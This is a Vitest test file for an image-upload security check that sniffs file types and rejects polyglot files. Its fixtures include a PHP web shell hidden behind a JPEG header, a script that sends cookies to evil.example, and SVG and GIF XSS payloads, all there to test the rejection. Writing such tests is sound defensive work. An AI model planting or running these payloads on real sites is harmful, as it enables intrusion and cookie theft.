import { randomBytes } from 'node:crypto';
import { describe, expect, it } from 'vitest';
import { MAX_UPLOAD_BYTES, assertSafeImage, findPolyglotSignature, sniffImageType } from '@/lib/security/upload';
import { SecurityEvent } from '@/models/SecurityEvent';
import { makeImageFile, setupTestDB } from '../../helpers';

setupTestDB();

const ctx = { ip: '203.0.113.5', path: '/api/recipes', userId: '507f1f77bcf86cd799439011' };
const file = (bytes: Uint8Array | Buffer, name = 'x.jpg', type = 'image/jpeg') => new File([bytes as BlobPart], name, { type });
const jpeg = (tail: Buffer = Buffer.alloc(64, 1)) => Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), tail]);
const png = (tail: Buffer = Buffer.alloc(64, 2)) => Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), tail]);
const webp = () => Buffer.concat([Buffer.from('RIFF'), Buffer.from([0x24, 0, 0, 0]), Buffer.from('WEBPVP8 '), Buffer.alloc(32, 3)]);

describe('image sniffing', () => {
  it('recognises JPEG, PNG and WebP by their magic bytes only', () => {
    expect(sniffImageType(jpeg())).toBe('jpeg');
    expect(sniffImageType(png())).toBe('png');
    expect(sniffImageType(webp())).toBe('webp');
    expect(sniffImageType(Buffer.from('GIF89a<script>alert(1)</script>'))).toBeNull();
    expect(sniffImageType(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'))).toBeNull();
    expect(sniffImageType(Buffer.from('MZ\x90\x00'))).toBeNull();
    expect(sniffImageType(Buffer.alloc(0))).toBeNull();
    expect(sniffImageType(Buffer.from([0xff, 0xd8]))).toBeNull(); // truncated
  });

  it('finds embedded code in any letter case but never flags ordinary binary data', () => {
    expect(findPolyglotSignature(jpeg(Buffer.from('<?php system($_GET[0]); ?>')))).toBe('<?php');
    expect(findPolyglotSignature(png(Buffer.from('xx<SCRIPT>alert(1)</SCRIPT>')))).toBe('<script');
    expect(findPolyglotSignature(jpeg(Buffer.from('<iframe src=x>')))).toBe('<iframe');
    expect(findPolyglotSignature(jpeg(Buffer.from('<img src=x onerror=alert(1)>')))).toBe('onerror=');
    // 4 MB of random bytes (like a real photo) must not trip the scan
    expect(findPolyglotSignature(randomBytes(4 * 1024 * 1024))).toBeNull();
  });
});

describe('assertSafeImage', () => {
  it('accepts real JPEG / PNG / WebP files and the fixture used by the recipe tests', async () => {
    expect(await assertSafeImage(file(jpeg()), ctx)).toBe('jpeg');
    expect(await assertSafeImage(file(png(), 'x.png', 'image/png'), ctx)).toBe('png');
    expect(await assertSafeImage(file(webp(), 'x.webp', 'image/webp'), ctx)).toBe('webp');
    expect(await assertSafeImage(makeImageFile(), ctx)).toBe('png');
    expect(await SecurityEvent.countDocuments()).toBe(0);
  });

  it.each([
    ['a PHP web shell hidden behind a JPEG header (shell.php.jpg)', () => file(jpeg(Buffer.from('<?php system($_GET["c"]); ?>')), 'shell.php.jpg'), 400],
    ['a script inside a PNG', () => file(png(Buffer.from('<script>fetch("//evil.example/?c="+document.cookie)</script>')), 'x.png', 'image/png'), 400],
    ['an SVG with a script', () => file(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'), 'x.svg', 'image/svg+xml'), 400],
    ['GIF89a + script polyglot', () => file(Buffer.from('GIF89a<script>alert(1)</script>'), 'x.gif', 'image/gif'), 400],
    ['an executable renamed to .png', () => file(Buffer.concat([Buffer.from('MZ'), Buffer.alloc(100)]), 'x.png', 'image/png'), 400],
    ['an empty file', () => file(Buffer.alloc(0)), 400],
    ['a file over the 5 MB cap', () => file(Buffer.concat([jpeg(), Buffer.alloc(MAX_UPLOAD_BYTES)])), 413],
  ])('rejects %s and logs upload_rejected', async (_label, make, status) => {
    await expect(assertSafeImage(make(), ctx)).rejects.toMatchObject({ status });
    const event = await SecurityEvent.findOne({ type: 'upload_rejected' }).lean();
    expect(event).toMatchObject({ blocked: true, severity: 'medium', path: '/api/recipes', owasp: 'A04' });
    expect(event?.ruleIds).toEqual([]);
    expect((event?.details as { reason?: string }).reason).toBeTruthy();
  });
});
